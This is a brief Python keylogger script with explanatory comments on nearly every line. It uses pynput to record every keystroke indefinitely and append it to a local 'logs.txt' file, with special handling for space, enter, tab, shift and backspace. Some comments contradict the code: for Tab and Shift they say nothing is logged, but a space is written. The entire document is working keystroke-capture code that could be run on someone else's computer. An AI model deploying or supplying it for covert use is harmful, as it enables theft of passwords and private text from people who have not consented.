# Imports the Listener class from the pynput.keyboard module. This class allows monitoring and controlling of keyboard input.
from pynput.keyboard import Listener
# Defines the name of the file where keystroke logs will be saved.
key_information = "logs.txt"

# Defines a function that writes the captured keystrokes to a file.
def write_to_file(key):
    # Converts the captured key into a string.
    log = str(key)
    # Removes single quotes from the string representation of the key.
    log = log.replace("'", "")

    # Checks if the captured key is the spacebar.
    if log == "Key.space":
        # Replaces the string representation of the spacebar with a space.
        log = " "
    # Checks if the captured key is the Enter key.
    if log == "Key.enter":
        # Replaces the string representation of the Enter key with a newline.
        log = "\n"
    # Checks if the captured key is the Tab key.
    if log == "Key.tab":
        # Replaces the string representation of the Tab key with an empty string (no logging for Tab).
        log = ' '
    # Checks if the captured key is the Shift key.
    if log == "Key.shift":
        # Replaces the string representation of the Shift key with an empty string (no logging for Shift).
        log = " "
    # Checks if the captured key is the Backspace key.
    if log == "Key.backspace":
        # Replaces the string representation of the Backspace key with a descriptive string indicating a backspace was pressed.
        log = " [BACKSPACE] "

    
    # Opens the log file in append mode.
    with open(key_information, "a") as f:
        f.write(log) # Writes the processed keystroke to the log file.

# Creates a Listener object that calls the write_to_file function whenever a key is pressed. The listener runs in a context manager, ensuring proper cleanup when done.
with Listener(on_press=write_to_file) as listener:
    # Blocks the main thread, waiting for the listener to complete. This keeps the listener running indefinitely, capturing keystrokes.
    listener.join()